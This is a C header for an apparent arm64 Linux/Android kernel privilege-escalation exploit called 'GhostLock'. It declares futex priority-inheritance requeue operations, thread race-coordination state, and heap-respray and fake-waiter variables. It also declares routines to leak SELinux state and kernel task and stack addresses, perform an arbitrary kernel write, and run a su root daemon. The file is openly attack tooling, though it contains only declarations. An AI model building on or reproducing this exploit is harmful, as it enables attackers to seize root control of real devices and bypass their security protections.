/* common.h -- shared declarations for the ET 5.4.86 GhostLock port */
#ifndef GHOSTLOCK54_COMMON_H
#define GHOSTLOCK54_COMMON_H

#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/perf_event.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <ucontext.h>
#include <unistd.h>

#include "kernel_offsets.h"

/* ---------------- logging ---------------- */
#define COLOR_GREEN   "\033[32m"
#define COLOR_RED     "\033[31m"
#define COLOR_YELLOW  "\033[33m"
#define COLOR_DEFAULT "\033[0m"

#define pr_error(fmt, ...) do { \
        printf(COLOR_RED "[!] " COLOR_DEFAULT fmt, ##__VA_ARGS__); \
        fflush(stdout); \
    } while (0)
#define pr_warning(fmt, ...) do { \
        printf(COLOR_RED "[-] " COLOR_DEFAULT fmt, ##__VA_ARGS__); \
        fflush(stdout); \
    } while (0)
#define pr_info(fmt, ...) do { \
        printf(COLOR_YELLOW "[*] " COLOR_DEFAULT fmt, ##__VA_ARGS__); \
        fflush(stdout); \
    } while (0)
#define pr_success(fmt, ...) do { \
        printf(COLOR_GREEN "[+] " COLOR_DEFAULT fmt, ##__VA_ARGS__); \
        fflush(stdout); \
    } while (0)

#define TIMER(label) pr_info("[T+%.0fms] %s\n", timer_ms(), label)

/* ---------------- arm64 perf regs ---------------- */
#define ARM64_REG_COUNT 33
#define ARM64_REG_MASK ((UINT64_C(1) << ARM64_REG_COUNT) - 1)

/* ---------------- futex ops ---------------- */
#define FUTEX_PRIVATE 128
#define LOCK_PI_PRIVATE (FUTEX_LOCK_PI | FUTEX_PRIVATE)
#define UNLOCK_PI_PRIVATE (FUTEX_UNLOCK_PI | FUTEX_PRIVATE)
#define WAIT_REQUEUE_PI_PRIVATE (FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE)
#define CMP_REQUEUE_PI_PRIVATE (FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE)

#define WAIT_UNTIL(cond, timeout_ms, what) do { \
    struct timespec _s, _n; clock_gettime(CLOCK_MONOTONIC, &_s); \
    for (;;) { \
      if (cond) break; \
      clock_gettime(CLOCK_MONOTONIC, &_n); \
      long _el = (_n.tv_sec - _s.tv_sec) * 1000L + \
                 (_n.tv_nsec - _s.tv_nsec) / 1000000L; \
      if (_el > (timeout_ms)) { \
        pr_error("timeout: %s\n", what); \
        _exit(3); \
      } \
      sched_yield(); \
    } \
  } while (0)

/* ---------------- globals ---------------- */
extern uint64_t g_text;
extern uint64_t g_selinux_state;
extern uint64_t g_write_value;
extern uint64_t g_y_task;
extern uint64_t g_syscall_sp;
extern uint64_t g_waiter;
extern uint64_t g_fake_lock;
extern int g_tid_y;
extern pid_t g_pid;
extern int g_armed;
extern int g_leak_only;

extern int pi1, pi2, cond;
extern atomic_int y_ready, y_locked_l2, x_locked_l1, y_parking, x_blocking;
extern atomic_int y_done, x_done;
extern atomic_int respray_ready, respray_done;
extern atomic_uintptr_t respray_parent, respray_value;
extern atomic_uintptr_t stamp_parent, stamp_value;
extern atomic_int stamp_done, stamp_status;
extern atomic_int g_park_y;

/* ---------------- prototypes ---------------- */
void timer_reset(void);
double timer_ms(void);
int wait_atomic_ms(atomic_int *v, long ms);
int read_enforce(void);
void log_context(const char *tag);
void log_self_status(void);

uint64_t leak_selinux_state(void);
uint64_t leak_task_from_status(const char *status_path);
uint64_t leak_syscall_sp(void);
int prepare_perf(void);
int selftest_perf_parser(void);

long raw_futex(volatile int *u1, long op, long val, long val2,
               volatile int *u2, long val3);
long raw_sched_setscheduler(int tid, int policy, struct sched_param *param);
struct k_fpsimd_context *find_fpsimd(unsigned char *p, unsigned char *end);
void sigusr2(int sig, siginfo_t *info, void *opaque);
void sigusr1(int sig);
int stamp_waiter(uint64_t parent, uint64_t value);
void *thread_y(void *unused);
void *thread_x(void *unused);
long trigger_pi(void);
int write_value(uint64_t target, uint64_t value);

int su_daemon(void);
int su_allow_default(void);
int su_client(int argc, char **argv);
int ctl_main(int argc, char **argv);

#endif

